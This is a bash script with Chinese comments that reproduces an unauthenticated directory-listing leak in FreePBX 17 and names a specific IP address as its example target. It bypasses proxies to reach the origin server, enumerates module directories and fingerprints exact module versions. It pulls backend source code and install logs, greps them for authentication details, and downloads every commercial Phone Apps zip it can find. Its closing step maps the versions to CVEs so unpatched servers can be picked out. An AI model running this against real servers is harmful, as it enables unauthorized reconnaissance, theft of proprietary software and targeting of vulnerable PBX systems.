#!/usr/bin/env bash
# FreePBX 17 Apache Options Indexes 未授权源码/版本/日志泄露 —— 复现脚本
# 用法: ./freepbx17_apache_indexes_leak.sh 208.97.227.57 [http|https]
# 要点: 必须 --noproxy '*' 直连源 IP，否则平台代理会返回伪造 502
set -u
HOST="${1:?usage: $0 <IP_or_host> [scheme]}"
SCHEME="${2:-http}"
BASE="$SCHEME://$HOST"
OUT="freepbx_leak_$(echo "$HOST" | tr ':/' '__')"
mkdir -p "$OUT"
C=(curl -sk --noproxy '*' -m 25)

say() { printf '\n=== %s ===\n' "$*"; }

# ---------- 0. 定性 ----------
say "0. index 是否开启 (阳性 + 阴性对照)"
${C[@]} -D "$OUT/index_admin_modules.hdr" -o "$OUT/index_admin_modules.html" \
        "$BASE/admin/modules/"
head -1 "$OUT/index_admin_modules.hdr"
grep -i '^server:' "$OUT/index_admin_modules.hdr"
if grep -qi 'Index of /admin/modules' "$OUT/index_admin_modules.html"; then
  echo "[HIT] /admin/modules/ 目录可列举 -> Options Indexes 开启"
else
  echo "[MISS] 未列举，可能已配置 Options -Indexes 或有鉴权，停止"
fi
# 阴性对照：不存在路径不应返回 Index 样式 200
code=$(${C[@]} -o /dev/null -w '%{http_code}' "$BASE/admin/modules/zzz12345nonexistent")
echo "对照 /admin/modules/zzz12345nonexistent -> $code (期望 404)"

# ---------- 1. 全量目录树 ----------
say "1. 顶层模块目录"
${C[@]} "$BASE/admin/modules/" | grep -oE 'href="[^"?]+/"' | sed 's/href="//;s/"//' | sort -u | tee "$OUT/modules.txt"

# ---------- 2. 精确版本清单 ----------
say "2. 各模块 module.xml 版本（补丁状态指纹）"
: > "$OUT/versions.txt"
for m in $(sed 's#/$##' "$OUT/modules.txt"); do
  v=$(${C[@]} "$BASE/admin/modules/$m/module.xml" 2>/dev/null \
      | grep -oE '<version>[^<]+</version>' | head -1 | sed 's/<[^>]*>//g')
  [ -n "${v:-}" ] && printf '%-24s %s\n' "$m" "$v" | tee -a "$OUT/versions.txt"
done

# ---------- 3. UCP node 后端源码与安装日志 ----------
say "3. ucp node 源码 / 依赖清单 / npm 安装日志"
for p in \
  "admin/modules/ucp/node/lib/server.js" \
  "admin/modules/ucp/node/package.json" \
  "admin/modules/ucp/node/package-lock.json" \
  "admin/modules/ucp/node/logs/install.log" ; do
  f="$OUT/$(echo "$p" | tr '/' '_')"
  ${C[@]} -o "$f" -w "%{http_code} %{content_type} %{size_download}\t$p\n" "$BASE/$p"
done
# 鉴权真相：io.use()/namespace 细节
grep -nE 'io\.of|\.use\(|checkAuth|namespace' "$OUT/admin_modules_ucp_node_lib_server.js" 2>/dev/null | head -40

# ---------- 4. restapps 与商业 Phone Apps 包 ----------
say "4. /restapps/ 列举与 zip 下载"
${C[@]} "$BASE/restapps/" -o "$OUT/index_restapps.html"
grep -oE 'href="[^"]+\.zip"' "$OUT/index_restapps.html" | sed 's/href="//;s/"//' | tee "$OUT/restapps_zips.txt"
while read -r z; do
  [ -z "$z" ] && continue
  ${C[@]} -o "$OUT/$z" -w "%{http_code} %{size_download}\t$z\n" "$BASE/restapps/$z"
done < "$OUT/restapps_zips.txt"

say "完成，产物在 $OUT/"
echo "下一步：用 versions.txt 对 CVE 的 fixed-in 版本比对；已修补的记为 negative，勿硬打。"
